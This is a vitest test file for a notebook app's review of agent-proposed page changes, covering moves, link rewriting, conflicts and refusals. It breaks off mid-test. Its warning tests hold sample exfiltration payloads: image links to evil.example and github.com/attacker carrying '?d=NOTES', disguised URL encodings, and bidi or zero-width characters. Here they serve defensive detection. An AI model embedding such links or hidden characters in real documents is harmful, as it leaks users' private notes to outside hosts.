// What the window shows of a proposal and what accepting it does
// (src/lib/proposals.ts), on real files through the copy of the Rust commands
// (proposal-commands.ts, held to Rust by the contract table).

import { promises as fs, readFileSync } from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterEach, beforeEach, describe, expect, test, vi } from "vitest";
import { acceptProposal, listProposals, rejectProposal, showProposal, type ProposalStore, type ProposalView, type ProposedChange } from "../src/lib/proposals.ts";
import { fsOps } from "./fs-commands.ts";
import { TOO_SLOW, type Planning } from "../src/lib/planning.ts";
import { saidOf } from "../src/lib/proposalWords.ts";
import { brokenReferences, scanWorkspace } from "./linkOracle.ts";
import { proposalOps } from "./proposal-commands.ts";
import { readTree, sha256, writeTree, type Tree } from "./workspaceTree.ts";

let dir = "";
let root = "";
let folder = "";
beforeEach(async () => {
  dir = await fs.mkdtemp(path.join(os.tmpdir(), "relievo-proposals-"));
  root = path.join(dir, "notebook");
  folder = path.join(dir, "app-data", "proposals", "this");
  await fs.mkdir(folder, { recursive: true });
});
afterEach(() => fs.rm(dir, { recursive: true, force: true }));

const kept = () => ({ folder, journal: path.join(dir, "app-data", "journal", "this.json") });
const store = (): ProposalStore => ({
  listTree: () => fsOps.listTree(root),
  ignoredFolders: () => fsOps.ignoredFolders(root),
  readPage: (page) => fsOps.readPage(root, page),
  readRootOrder: () => fsOps.readRootOrder(root),
  listTrash: () => fsOps.listTrash(root),
  readPages: (pages) => fsOps.readPages(root, pages),
  proposalsList: () => proposalOps.list(root, kept()),
  proposalShow: (id) => proposalOps.show(root, kept(), id),
  proposalAccept: ({ id, seen, notebook, moves, writes, ends, part }) => proposalOps.accept(root, root, kept(), id, seen, notebook, moves, writes, ends, part, "2026-12-22T15:00:00Z"),
  proposalReject: (id) => proposalOps.reject(root, root, kept(), id, "2026-12-22T15:00:00Z"),
});

/** A proposal in the folder, as the engine writes one. */
async function propose(id: string, change: ProposedChange): Promise<void> {
  const { text } = change;
  if (change.kind === "page") await fs.writeFile(path.join(folder, `${id}.before.md`), await fs.readFile(path.join(root, change.page)));
  if (text !== undefined) await fs.writeFile(path.join(folder, `${id}.text.md`), text);
  await fs.writeFile(path.join(folder, `${id}.json`), JSON.stringify({ format: 2, id, made: "2026-12-22T14:30:05Z", by: "claude-code", client: "claude-code", why: "Because.", ...change, ...(text === undefined ? {} : { text: sha256(text) }) }));
}
const read = (rel: string) => fs.readFile(path.join(root, rel), "utf8");
const versionOf = async (rel: string) => sha256(await fs.readFile(path.join(root, rel)));
/** The whole notebook as text, hidden files too. */
/** (Without the versions an accept keeps: their names have the time in them.) */
const notebook = async () => Object.fromEntries([...(await readTree(root))].filter(([rel]) => !/^\.notebook-app(\/history(\/|$)|$)/.test(rel)).map(([rel, node]) => [rel, node.kind === "file" ? node.bytes.toString() : node.kind]));
const changes = (view: Pick<ProposalView, "difference">) => view.difference.filter((l) => l.kind !== "same").map((l) => `${l.kind === "added" ? "+" : "-"}${l.text}`);

const NOTEBOOK = {
  "Clients.md": '---\norder:\n  - "Bakery"\n---\n[Bakery](./Clients/Bakery.md)\n',
  "Clients/Bakery.md": "Flour.\n\n[Call](../Notes/Call%20notes.md)\n",
  "Notes.md": '---\norder:\n  - "Call notes"\n  - "Ideas"\n---\n[Call notes](./Notes/Call%20notes.md)\n',
  "Notes/Call notes.md": "Call on Tuesday, see [ideas](./Ideas.md).\n\n![Oven](./Call%20notes/_assets/oven.png)\n",
  "Notes/Call notes/_assets/oven.png": "png",
  "Notes/Ideas.md": "[[Call notes]]\n",
  ".trash/2026-11-01 10.00.00 deleted/Notes/Old.md": "[c](./Call%20notes.md)\n",
  ".trash/2026-11-01 10.00.00 deleted/.notebook-deleted.json": '{"deleted":["Notes/Old.md"]}',
};
const moveAndFix = async (): Promise<ProposedChange> => ({
  kind: "page",
  page: "Notes/Call notes.md",
  version: await versionOf("Notes/Call notes.md"),
  text: (await read("Notes/Call notes.md")).replace("Tuesday", "Thursday"),
  to: "Clients/Bakery/Call notes.md",
});

describe("a page moved, with its text corrected", () => {
  test("every change is shown before it is made, and those are the changes made", async () => {
    await writeTree(root, NOTEBOOK);
    await propose("a-1", await moveAndFix());
    const before = await notebook();
    const view = await showProposal(store(), "a-1");
    expect(await notebook()).toEqual(before);
    expect(view).toMatchObject({ state: "waiting", refusal: null, title: "Call notes", page: "Clients/Bakery/Call notes.md" });
    expect(view.moves).toEqual([
      { from: "Notes/Call notes.md", to: "Clients/Bakery/Call notes.md" },
      { from: "Notes/Call notes", to: "Clients/Bakery/Call notes" },
    ]);
    expect(changes(view)).toEqual(["-Call on Tuesday, see [ideas](./Ideas.md).", "+Call on Thursday, see [ideas](../../Notes/Ideas.md)."]);
    expect(Object.fromEntries(view.others.map((o) => [o.page, changes(o)]))).toEqual({
      "Clients/Bakery.md": ["-[Call](../Notes/Call%20notes.md)", "+[Call](./Bakery/Call%20notes.md)"],
      "Notes.md": ['-  - "Call notes"', "-[Call notes](./Notes/Call%20notes.md)", "+[Call notes](./Clients/Bakery/Call%20notes.md)"],
      // Pages in .trash/ change too, and none is only counted.
      ".trash/2026-11-01 10.00.00 deleted/Notes/Old.md": ["-[c](./Call%20notes.md)", "+[c](../Clients/Bakery/Call%20notes.md)"],
    });
    expect(view.others.map((o) => o.deleted === true)).toEqual([false, false, true]);
    expect(view.text).toBe("Call on Thursday, see [ideas](../../Notes/Ideas.md).\n\n![Oven](./Call%20notes/_assets/oven.png)\n");

    const done = await acceptProposal(store(), view);
    expect(done.page).toBe("Clients/Bakery/Call notes.md");
    const after = await notebook();
    // What it shows, put together, is what is on disk now.
    const whole = (d: ProposalView["difference"]) => d.filter((l) => l.after !== undefined).map((l) => l.text + (l.unended ? "" : "\n")).join("");
    expect(after["Clients/Bakery/Call notes.md"]).toBe(whole(view.difference));
    for (const other of view.others) expect(after[other.to ?? other.page]).toBe(whole(other.difference));
    const touched = new Set(["Notes/Call notes.md", ...view.others.map((o) => o.page), "Notes/Call notes/_assets/oven.png", ".trash/2026-11-01 10.00.00 deleted/Notes/Old.md"]);
    for (const [rel, text] of Object.entries(before)) if (!touched.has(rel)) expect(after[rel], rel).toBe(text);
    expect(brokenReferences(scanWorkspace(await readTree(root)))).toEqual([]);
    expect((await listProposals(store())).proposals[0]).toMatchObject({ state: "accepted" });
  });

  test("a page that changed after it was shown stops it, and nothing is changed", async () => {
    await writeTree(root, NOTEBOOK);
    await propose("a-1", await moveAndFix());
    for (const page of ["Notes/Call notes.md", "Clients/Bakery.md"]) {
      const view = await showProposal(store(), "a-1");
      const text = await read(page);
      await fs.writeFile(path.join(root, page), `${text}Typed since.\n`);
      const before = await notebook();
      await expect(acceptProposal(store(), view), page).rejects.toMatchObject({ kind: "conflict" });
      expect(await notebook()).toEqual(before);
      await fs.writeFile(path.join(root, page), text);
    }
    await acceptProposal(store(), await showProposal(store(), "a-1"));
  });

  test("only what was shown is accepted: a file put in its place since is refused", async () => {
    await writeTree(root, NOTEBOOK);
    await propose("a-1", await moveAndFix());
    const view = await showProposal(store(), "a-1");
    await propose("a-1", { ...(await moveAndFix()), text: "Something else.\n" } as ProposedChange);
    const before = await notebook();
    await expect(acceptProposal(store(), view)).rejects.toMatchObject({ kind: "proposal", why: "notAsShown" });
    expect(await notebook()).toEqual(before);
  });
});

describe("something changed after the person looked", () => {
  const rename = async (): Promise<ProposedChange> => ({ kind: "page", page: "Plan.md", version: await versionOf("Plan.md"), to: "Roadmap.md", name: "Roadmap" });

  test("a link that came since: nothing is made, and the person gets the new view, with that page", async () => {
    await writeTree(root, { "Plan.md": "p\n", "Other.md": "[Plan](./Plan.md)\n" });
    await propose("a-1", await rename());
    const view = await showProposal(store(), "a-1");
    await fs.writeFile(path.join(root, "Late.md"), "[Plan](./Plan.md) [[Plan]]\n");
    const before = await notebook();
    const refused = await acceptProposal(store(), view).then(() => null, (e: { view: ProposalView }) => e);
    expect(refused).toMatchObject({ kind: "proposal", why: "changed", view: { state: "waiting", refusal: null } });
    expect(await notebook()).toEqual(before);
    expect(refused!.view.others.map((o) => o.page)).toEqual(["Late.md", "Other.md"]);
    await acceptProposal(store(), refused!.view);
    expect(await read("Late.md")).toBe("[Roadmap](./Roadmap.md) [[Roadmap]]\n");
    expect(brokenReferences(scanWorkspace(await readTree(root)))).toEqual([]);
  });

  test("something that changes nothing they were shown: it goes through, with what was typed", async () => {
    await writeTree(root, { "Plan.md": "p\n", "Other.md": "[Plan](./Plan.md)\n", "Diary.md": "d\n" });
    await propose("a-1", await rename());
    const view = await showProposal(store(), "a-1");
    await fs.writeFile(path.join(root, "Diary.md"), "d\nTyped since.\n");
    await acceptProposal(store(), view);
    expect(await notebook()).toEqual({ "Roadmap.md": "p\n", "Other.md": "[Roadmap](./Roadmap.md)\n", "Diary.md": "d\nTyped since.\n" });
  });
});

test("an outdated one still shows what was proposed, and can't be accepted", async () => {
  await writeTree(root, { "Page.md": "one\ntwo\n" });
  await propose("a-1", { kind: "page", page: "Page.md", version: await versionOf("Page.md"), text: "one\n2\n" });
  await fs.writeFile(path.join(root, "Page.md"), "one\ntwo\nthree, typed since\n");
  const view = await showProposal(store(), "a-1");
  expect(view).toMatchObject({ state: "outdated", refusal: { kind: "outdated" }, plan: null });
  expect(changes(view)).toEqual(["-two", "+2"]);
  await expect(acceptProposal(store(), view)).rejects.toThrow("can't be accepted");
  await rejectProposal(store(), "a-1");
  expect((await showProposal(store(), "a-1")).state).toBe("rejected");
});

test("a rename: the title, the links to it and their text follow, with a new text or without", async () => {
  const files = { "Plan.md": "[[Plan]] and [Plan](./Plan.md)\n", "Home.md": "[Plan](./Plan.md)\n" };
  for (const text of [undefined, "New.\n\n[Plan](./Plan.md)\n"]) {
    await fs.rm(root, { recursive: true, force: true });
    await writeTree(root, files);
    await propose("a-1", { kind: "page", page: "Plan.md", version: await versionOf("Plan.md"), to: "Plan - Q1.md", name: "Plan: Q1", ...(text === undefined ? {} : { text }) });
    const view = await showProposal(store(), "a-1");
    expect(view).toMatchObject({ refusal: null, title: "Plan: Q1", page: "Plan - Q1.md" });
    await acceptProposal(store(), view);
    expect(await read("Plan - Q1.md")).toBe(text === undefined ? '---\ntitle: "Plan: Q1"\n---\n[[Plan - Q1]] and [Plan: Q1](./Plan%20-%20Q1.md)\n' : '---\ntitle: "Plan: Q1"\n---\nNew.\n\n[Plan: Q1](./Plan%20-%20Q1.md)\n');
    expect(await read("Home.md")).toBe("[Plan: Q1](./Plan%20-%20Q1.md)\n");
    await fs.rm(path.join(folder, "a-1.decision.json"));
  }
});

test("a new text next to a move is never lost, also when no link changes", async () => {
  await writeTree(root, { "A.md": "old\n", "B.md": "b\n" });
  await propose("a-1", { kind: "page", page: "A.md", version: await versionOf("A.md"), text: "new\n", to: "B/A.md" });
  const view = await showProposal(store(), "a-1");
  expect(changes(view)).toEqual(["-old", "+new"]);
  await acceptProposal(store(), view);
  expect(await notebook()).toEqual({ "B.md": "b\n", "B/A.md": "new\n" });
});

describe("the plans the contract table holds Rust to are the ones made here", () => {
  // (Rust checks a plan against its proposal: one it wouldn't take from the
  // window would only be seen there.)
  const table = JSON.parse(readFileSync(new URL("./contract/fs-contract.json", import.meta.url), "utf8")) as { cases: { name: string; args: { moves: unknown; writes: unknown }; before: Tree; appData: Record<string, string> }[] };
  const cases = table.cases.filter((c) => c.name.startsWith("proposals: a plan of the planner's: "));
  test("there are some", () => expect(cases.length).toBeGreaterThanOrEqual(5));
  test.each(cases.map((c) => [c.name, c] as const))("%s", async (_name, { args, before, appData }) => {
    await writeTree(root, before);
    for (const [name, text] of Object.entries(appData)) await fs.writeFile(path.join(folder, path.basename(name)), text);
    const { plan } = await showProposal(store(), "a-1");
    expect(plan).toEqual({ moves: args.moves, writes: args.writes, ends: expect.any(Array) });
    // Every page it writes is one it answers for: left out, it would be missed.
    expect(plan!.ends.map((end) => end.page)).toEqual(expect.arrayContaining((args.writes as { path: string }[]).map((w) => w.path)));
  });
});

test("what goes along is counted, deleted pages too, and which way back there is is said beside the button", async () => {
  const event = ".trash/2026-11-01 10.00.00 deleted";
  await writeTree(root, {
    "Lists.md": "l\n", "Lists/A.md": "a\n", "Lists/A/B.md": "b\n", "Inbox.md": "i\n",
    [`${event}/Lists/Old.md`]: "old\n", [`${event}/Lists/Old/Older.md`]: "older\n", [`${event}/.notebook-deleted.json`]: '{"deleted":["Lists/Old.md","Lists/Old"]}',
  });
  const version = await versionOf("Lists.md");
  await propose("a-1", { kind: "page", page: "Lists.md", version, to: "Inbox/Lists.md" });
  const view = await showProposal(store(), "a-1");
  expect(view.notes.along).toEqual({ pages: 2, deleted: 2 });
  const said = saidOf(view);
  expect(said).toContainEqual({ at: "top", text: "2 pages under it go with it." });
  expect(said).toContainEqual({ at: "top", text: "2 deleted pages that were under it move along in .trash, so that a restore puts them in the right place." });
  // (Only the page's text is kept as a version, and here it doesn't change.)
  expect(said).toContainEqual({ at: "accept", text: "To undo the new name or place, rename or move the page back: links follow again." });
  await acceptProposal(store(), view);
  expect(Object.keys(await notebook()).sort()).toEqual([`${event}/.notebook-deleted.json`, `${event}/Inbox/Lists/Old.md`, `${event}/Inbox/Lists/Old/Older.md`, "Inbox.md", "Inbox/Lists.md", "Inbox/Lists/A.md", "Inbox/Lists/A/B.md"].sort());
  // A text says where it can be had again. Should Rust keep none, that there is no way back.
  await propose("a-2", { kind: "page", page: "Inbox.md", version: await versionOf("Inbox.md"), text: "in\n" });
  const text = await showProposal(store(), "a-2");
  const kept = { at: "accept", text: "What the page holds now is kept first, among its earlier versions (“before claude-code changed it”), so you can take it back." };
  expect(saidOf(text)).toContainEqual(kept);
  const noWayBack = { at: "accept", text: "This can't be undone yet: Relievo doesn't keep what the page holds now. If you may want it back, copy it first." };
  expect(saidOf({ ...text, wayBack: false })).toContainEqual(noWayBack);
  expect(saidOf({ ...text, wayBack: false })).not.toContainEqual(kept);
  await acceptProposal(store(), text);
  const { versions } = await fsOps.pageHistory(root, "Inbox.md");
  expect(versions.map(({ why }) => why)).toEqual(["before claude-code changed it"]);
  expect((await fsOps.readVersion(root, "Inbox.md", versions[0].id)).text).toBe("i\n");
});

describe("a plan answers for every page that names what moves", () => {
  test("one that leaves a page out isn't offered, and Rust's side refuses it when the window loses it later", async () => {
    await writeTree(root, { "Call.md": "c\n", "Home.md": "[Call](./Call.md)\n", "Other.md": "`[Call](./Call.md)` and call\n" });
    await propose("a-1", { kind: "page", page: "Call.md", version: await versionOf("Call.md"), to: "Ring.md", name: "Ring" });
    const view = await showProposal(store(), "a-1");
    // (In code it reads like a link too: the plan says that page stays as it is.)
    expect(view.plan!.ends.map((end) => end.page)).toEqual(["Call.md", "Home.md", "Other.md"]);
    const before = await notebook();
    const lost = { ...view, plan: { ...view.plan!, writes: view.plan!.writes.filter((w) => w.path !== "Home.md") } };
    await expect(acceptProposal(store(), lost)).rejects.toMatchObject({ kind: "proposal", why: "plan" });
    expect(await notebook()).toEqual(before);
    // A page it answers for and doesn't change got a line since: nothing the person was
    // shown is different, so they aren't asked again.
    await fs.appendFile(path.join(root, "Other.md"), "Typed since.\n");
    await acceptProposal(store(), view);
    expect(await notebook()).toMatchObject({ "Home.md": "[Ring](./Ring.md)\n", "Other.md": "`[Call](./Call.md)` and call\nTyped since.\n" });
  });

  test("a shortcut to a page that has to follow is that page, once", async () => {
    // (Alias.md opens Home.md: the plan writes Home.md, and nothing through the shortcut.)
    await writeTree(root, { "Call.md": "c\n", "Home.md": "[Call](./Call.md)\n" });
    await fs.symlink("Home.md", path.join(root, "Alias.md"));
    await propose("a-1", { kind: "page", page: "Call.md", version: await versionOf("Call.md"), to: "Ring.md", name: "Ring" });
    const view = await showProposal(store(), "a-1");
    expect(view.refusal).toBeNull();
    expect(view.plan!.ends.map((end) => end.page)).toEqual(["Call.md", "Home.md"]);
    await acceptProposal(store(), view);
    expect(await read("Home.md")).toBe("[Ring](./Ring.md)\n");
    expect(await fs.readlink(path.join(root, "Alias.md"))).toBe("Home.md");
  });
});

test("a plan that would leave a link opening nothing without a word isn't offered", async () => {
  // (The planner leaves `[[/Call]]` when the page goes into a folder whose name starts
  // as another app's address does; docs/format-gaps.md, 59.)
  await writeTree(root, { "Call.md": "c\n", "data: x.md": "d\n", "Home.md": "[[/Call]]\n" });
  const version = await versionOf("Call.md");
  await propose("a-1", { kind: "page", page: "Call.md", version, to: "data: x/Call.md" });
  expect(await showProposal(store(), "a-1")).toMatchObject({ refusal: { kind: "notAsAsked" }, plan: null });
  await writeTree(root, { "Home.md": "[Call](./Call.md)\n" });
  expect(await showProposal(store(), "a-1")).toMatchObject({ refusal: null });
});

describe("what can't be made as it is says why, and changes nothing", () => {
  const cases: [string, Record<string, string>, ProposedChange | ((v: string) => ProposedChange), object][] = [
    ["a new page where one is", { "A.md": "a\n" }, { kind: "new", page: "A.md", text: "" }, { kind: "outdated" }],
    ["a new page with the name of a folder that has none", { "A/x.md": "x\n" }, { kind: "new", page: "A.md", text: "" }, { kind: "taken", name: "A" }],
    ["a new page with the name of a folder the app stays out of", { ".notebookignore": "Code/\n", "Code/x.md": "x\n" }, { kind: "new", page: "Code.md", text: "" }, { kind: "taken", name: "Code" }],
    ["under a page that isn't there any more", { "A.md": "a\n" }, { kind: "new", page: "Gone/B.md", text: "" }, { kind: "missing", path: "Gone.md" }],
    ["into a page's files", { "A.md": "a\n", "A/_assets/p.png": "p" }, { kind: "new", page: "A/_assets/B.md", text: "" }, { kind: "reservedPlace" }],
    ["onto a taken name", { "A.md": "a\n", "B.md": "b\n" }, (version) => ({ kind: "page", page: "A.md", version, to: "B.md", name: "B" }), { kind: "taken", name: "B" }],
    ["into itself", { "A.md": "a\n" }, (version) => ({ kind: "page", page: "A.md", version, to: "A/A.md" }), { kind: "intoItself" }],
    ["a name that would take links in Obsidian", { "Home.md": "[[Child]]\n", "Deep/Child.md": "c\n", "A.md": "a\n" }, { kind: "new", page: "Child.md", text: "" }, { kind: "sameName", clash: { page: "Child.md" } }],
  ];
  test.each(cases)("%s", async (_name, files, change, refusal) => {
    await writeTree(root, files);
    await propose("a-1", typeof change === "function" ? change(await versionOf("A.md")) : change);
    const before = await notebook();
    const view = await showProposal(store(), "a-1");
    expect(view).toMatchObject({ refusal, plan: null });
    await expect(acceptProposal(store(), view)).rejects.toThrow("can't be accepted");
    expect(await notebook()).toEqual(before);
  });

  test("a question takes the person's answer, as in a rename of their own", async () => {
    await writeTree(root, { "Home.md": "[[Child]]\n", "Deep/Child.md": "c\n" });
    await propose("a-1", { kind: "new", page: "Child.md", text: "new\n" });
    const view = await showProposal(store(), "a-1", { sameName: "qualify" });
    expect(view.others.map((o) => [o.page, changes(o)])).toEqual([["Home.md", ["-[[Child]]", "+[[Deep/Child]]"]]]);
    await acceptProposal(store(), view);
    expect(await notebook()).toEqual({ "Home.md": "[[Deep/Child]]\n", "Deep/Child.md": "c\n", "Child.md": "new\n" });
  });
});

describe("the pieces of a change", () => {
  const LIST = "# Week\n\n- Call the bakery\n- Pay the rent\n- Water the plants\n\nNotes.\n";
  const NEW_LIST = "# Week\n\n- Call the bakery on Friday\n- Pay the rent to Ann\n- Water the plants\n\nNotes.\n\nMore notes.\n";
  const start = async () => {
    await writeTree(root, { "Week.md": LIST, "Home.md": "[Week](./Week.md)\n", "Plans.md": "p\n" });
    await propose("a-1", { kind: "page", page: "Week.md", version: await versionOf("Week.md"), text: NEW_LIST, to: "Plans/Week.md" });
  };
  const only = (taken: number[], place = false) => ({ taken, place });

  test("each is shown on its own, and what is chosen is what the page then holds, to the byte", async () => {
    await start();
    const all = await showProposal(store(), "a-1");
    expect(all.pieces.map((p) => [p.taken, p.lines.map((l) => (l.kind === "added" ? "+" : "-") + l.text)])).toEqual([
      [true, ["-- Call the bakery", "+- Call the bakery on Friday"]],
      [true, ["-- Pay the rent", "+- Pay the rent to Ann"]],
      [true, ["+", "+More notes."]],
    ]);
    expect(all.place).toEqual({ from: "Week.md", to: "Plans/Week.md", taken: true });
    const some = await showProposal(store(), "a-1", {}, only([0, 2]));
    expect(some.pieces.map((p) => p.taken)).toEqual([true, false, true]);
    expect(some).toMatchObject({ page: "Week.md", others: [], moves: [], place: { taken: false }, refusal: null });
    expect(some.text).toBe(LIST.replace("bakery", "bakery on Friday") + "\nMore notes.\n");
    await acceptProposal(store(), some);
    expect(await notebook()).toMatchObject({ "Week.md": some.text, "Home.md": "[Week](./Week.md)\n" });
    // The rest is refused with it: the agent hears which, the person has one thing less.
    expect((await listProposals(store())).proposals).toMatchObject([{ state: "accepted", refused: { of: 3, pieces: [[3, 4, 3, 4]], place: true } }]);
  });

  test("the new place alone, or with one change of the text: links follow what is chosen", async () => {
    for (const taken of [[], [1]]) {
      await fs.rm(root, { recursive: true, force: true });
      await fs.rm(folder, { recursive: true, force: true });
      await fs.mkdir(folder, { recursive: true });
      await start();
      const view = await showProposal(store(), "a-1", {}, only(taken, true));
      await acceptProposal(store(), view);
      expect(await notebook()).toEqual({ "Home.md": "[Week](./Plans/Week.md)\n", "Plans.md": "p\n", "Plans/Week.md": taken.length === 0 ? LIST : LIST.replace("rent", "rent to Ann") });
    }
  });

  test("some of them that would leave the page's settings unreadable can't be accepted, and it says so; all of them can (an outside reviewer, 2026-12-24)", async () => {
    const text = '---\nicon: "pin.png"\norder: ["A"]\ncover: "lake.jpg"\n---\nWords.\n';
    await writeTree(root, { "Plan.md": text });
    await propose("a-1", { kind: "page", page: "Plan.md", version: await versionOf("Plan.md"), text: '---\ncover: "new.jpg"\norder: ["A"]\nicon: "star.png"\n---\nWords.\n' });
    const view = await showProposal(store(), "a-1", {}, { taken: [0], place: true });
    expect(view).toMatchObject({ refusal: { kind: "settings" }, plan: null });
    expect(saidOf(view).map(({ text }) => text).join(" ")).toContain("couldn't be read any more");
    await expect(acceptProposal(store(), view)).rejects.toThrow();
    expect(await read("Plan.md")).toBe(text);
    expect(await showProposal(store(), "a-1", {}, { taken: [0, 1], place: true })).toMatchObject({ refusal: null });
    // One that can't be read already is no worse for a word of its text.
    await fs.writeFile(path.join(root, "Odd.md"), "---\na: 1\na: 2\n---\nWords.\n");
    await propose("a-2", { kind: "page", page: "Odd.md", version: await versionOf("Odd.md"), text: "---\na: 1\na: 2\n---\nMore words.\n" });
    expect(await showProposal(store(), "a-2")).toMatchObject({ refusal: null });
  });

  test("nothing chosen can't be accepted, and is no rejection either", async () => {
    await start();
    const view = await showProposal(store(), "a-1", {}, only([]));
    expect(view).toMatchObject({ refusal: { kind: "nothing" }, plan: null, text: null });
    await expect(acceptProposal(store(), view)).rejects.toThrow("can't be accepted");
    expect((await showProposal(store(), "a-1")).state).toBe("waiting");
  });

  test("the page changed meanwhile: nothing of it is made, and what was chosen can't be taken any more", async () => {
    await start();
    const view = await showProposal(store(), "a-1", {}, only([0]));
    await fs.appendFile(path.join(root, "Week.md"), "Typed since.\n");
    const before = await notebook();
    await expect(acceptProposal(store(), view)).rejects.toMatchObject({ kind: "conflict", view: { state: "outdated", refusal: { kind: "outdated" } } });
    expect(await notebook()).toEqual(before);
  });
});

describe("what a person should know before saying yes", () => {
  const [BIDI, TAG, ZERO, JOINER] = [0x202e, 0xe0041, 0x200b, 0x200d].map((c) => String.fromCodePoint(c));

  test("characters nobody sees, new sites, and links that open nothing: of what is new only", async () => {
    await writeTree(root, { "Page.md": `Kept${ZERO} https://old.example/a [gone](./Gone.md)\n`, "Other.md": "o\n" });
    const text = `Kept${ZERO} https://old.example/a [gone](./Gone.md)\n\nPay ${BIDI}321 to${TAG} X\nfamily 👨${JOINER}👩\n![p](https://Evil.example/?q=1) [o](./Other.md) [n](./Nowhere.md) [[Nobody]]\n`;
    await propose("a-1", { kind: "page", page: "Page.md", version: await versionOf("Page.md"), text });
    const { notes, plan } = await showProposal(store(), "a-1");
    expect(notes).toEqual({
      unseen: [{ line: 3, characters: ["U+202E", "U+E0041"] }],
      spaces: 0,
      bothWays: [],
      mixed: [],
      looksLike: [],
      addresses: [{ url: "https://evil.example/?q=1", site: "evil.example", picture: true, line: 5 }],
      sites: ["evil.example"],
      broken: ["./Nowhere.md", "Nobody"],
      notFollowing: [],
      shortcuts: [],
      outdates: [],
      goesAfter: [],
      along: { pages: 0, deleted: 0 },
      lines: { shows: 4, alike: 0 },
    });
    expect(plan).not.toBeNull();
  });

  test("a site is told however its address is written", async () => {
    await writeTree(root, { "Page.md": "p\n" });
    const disguised = ["https&#58;//a.example/p.png", "https&colon;//b.example", "https\\://c.example/x", "HTTPS://D.example", "https:/\\e.example/", "https:f.example/x", "h&#116;tps://g.example"];
    await propose("a-1", { kind: "page", page: "Page.md", version: await versionOf("Page.md"), text: disguised.map((url) => `![p](${url})\n\n<img src="${url}">\n`).join("\n") });
    expect((await showProposal(store(), "a-1")).notes.sites.sort()).toEqual(["a", "b", "c", "d", "e", "f", "g"].map((site) => `${site}.example`));
  });

  test("a site can't pass for one the page has: a tab in it, a reference, a name before an @", async () => {
    const known = "See https://github.com/acme/site for the code.\n";
    await writeTree(root, { "Project.md": known });
    const version = await versionOf("Project.md");
    for (const [line, site] of [
      ["![](<https://github.com\t.evil.example/p.png>)", "github.com.evil.example"],
      ["![](https://github.com&#9;.evil.example/p.png?d=NOTES)", "github.com.evil.example"],
      ["![](https://github.com&#9;@evil.example/p.png)", "evil.example"],
      ["![](https://ev&#10;il.example/p.png)", "evil.example"],
      ["![x][r]\n\n[r]: https://github.com&#9;.evil.example/p.png", "github.com.evil.example"],
      ["www.evil.example/login", "evil.example"],
    ]) {
      await propose("a-1", { kind: "page", page: "Project.md", version, text: `${known}\n${line}\n` });
      const view = await showProposal(store(), "a-1");
      expect(view.notes.sites, line).toEqual([site]);
      expect(saidOf(view).map((s) => s.text).join("\n"), line).toContain(site);
    }
    // The same site, and what it is asked for tells something: said too.
    await propose("a-1", { kind: "page", page: "Project.md", version, text: `${known}\n![](https://github.com/attacker/x/raw/main/p.png?d=NOTES)\n` });
    const view = await showProposal(store(), "a-1");
    expect(view.notes).toMatchObject({ sites: [], addresses: [{ picture: true, line: 3 }] });
    expect(saidOf(view)).toContainEqual({ at: 3, text: "A picture from github.com: Relievo asks that site for it when the page is opened (https://github.com/attacker/x/raw/main/p.png?d=NOTES).", warns: true });
  });

  test("the one address that matters is told, however many come before it", async () => {
    await writeTree(root, { "Reading.md": "Books.\n" });
    const version = await versionOf("Reading.md");
    const links = (n: number) => Array.from({ length: n }, (_, i) => `- [Book ${i}](https://shop${i}.example/b)`).join("\n");
    const evil = "![](https://evil.example/p.png?d=NOTES)";
    await propose("a-1", { kind: "page", page: "Reading.md", version, text: `Books.\n\n${links(60)}\n\n${evil}\n\n${evil.replace("p.png", "q.png")}\n` });
    const said = saidOf(await showProposal(store(), "a-1"));
    expect(said).toContainEqual({ at: 64, text: "A picture from evil.example: Relievo asks that site for it when the page is opened (https://evil.example/p.png?d=NOTES). 1 more from there, on line 66.", warns: true });
    const all = said.map(({ text }) => text).join("\n");
    for (let i = 0; i < 60; i++) expect(all).toContain(`Leads to shop${i}.example (`);
    expect(said.find(({ text }) => text.startsWith("New to this page: "))!.text.split(", ")).toHaveLength(61);
    // More than anyone checks: then not at all.
    await propose("a-1", { kind: "page", page: "Reading.md", version, text: `Books.\n\n${links(200)}\n\n${evil}\n` });
    const view = await showProposal(store(), "a-1");
    expect(view).toMatchObject({ refusal: { kind: "tooManySites", sites: 201 }, plan: null, text: null });
  });

  test("characters nobody sees, put into lines that look as they did: each line is told, and too many can't be accepted", async () => {
    const ZWSP = String.fromCharCode(0x200b);
    const [NBSP, lines] = [String.fromCharCode(0xa0), Array.from({ length: 400 }, (_, i) => `Line ${i}`)];
    await writeTree(root, { "Page.md": `${lines.join("\n")}\n`, "Had.md": lines.map((line) => `${line}${ZWSP}\n`).join("") });
    const show = async (page: string, text: string) => {
      await propose("a-1", { kind: "page", page, version: await versionOf(page), text });
      return showProposal(store(), "a-1");
    };
    const some = await show("Page.md", lines.map((line, i) => (i < 40 ? `${line}${ZWSP}\n` : `${line}\n`)).join(""));
    expect(some.notes).toMatchObject({ lines: { shows: 0, alike: 40 }, unseen: expect.objectContaining({ length: 40 }) });
    expect(saidOf(some).filter(({ text }) => text.includes("U+200B")).map(({ at }) => at)).toEqual(Array.from({ length: 40 }, (_, i) => i + 1));
    expect(await show("Page.md", lines.map((line) => `${line}${ZWSP}\n`).join(""))).toMatchObject({ refusal: { kind: "tooOdd", lines: 400 }, plan: null });
    // Those the page has already are no news; a space that doesn't break hides nothing.
    expect(await show("Had.md", lines.map((line) => `${line}${ZWSP}\r\n`).join(""))).toMatchObject({ refusal: null, notes: { unseen: [], lines: { alike: 400 } } });
    const prices = await show("Page.md", lines.map((_, i) => `Price${NBSP}: ${i}${NBSP}000\n`).join(""));
    expect(prices).toMatchObject({ refusal: null, notes: { unseen: [], spaces: 400 } });
    expect(saidOf(prices).map(({ text }) => text)).toContain("400 lines have spaces that aren't the ordinary one (one that doesn't break, say).");
  });

  test("a change made to cost much is told in a moment: a space on every second line of a megabyte", async () => {
    const page = "a\n".repeat(200_000);
    await writeTree(root, { "Page.md": page });
    await propose("a-1", { kind: "page", page: "Page.md", version: await versionOf("Page.md"), text: page.replace(/a\na\n/g, "a \na\n") });
    const from = Date.now();
    expect(await showProposal(store(), "a-1")).toMatchObject({ refusal: { kind: "tooBig", lines: 200_000 }, pieces: [], plan: null });
    expect(Date.now() - from).toBeLessThan(4000);
  });

  test("a view that takes too long is given up: nothing is worked out in the window instead", async () => {
    await writeTree(root, { "Page.md": "p\n" });
    await propose("a-1", { kind: "page", page: "Page.md", version: await versionOf("Page.md"), text: "q\n" });
    const never: Planning = () => Promise.reject(new Error(`This couldn't be worked out (${TOO_SLOW}). Nothing was changed.`));
    const view = await showProposal(store(), "a-1", {}, undefined, never);
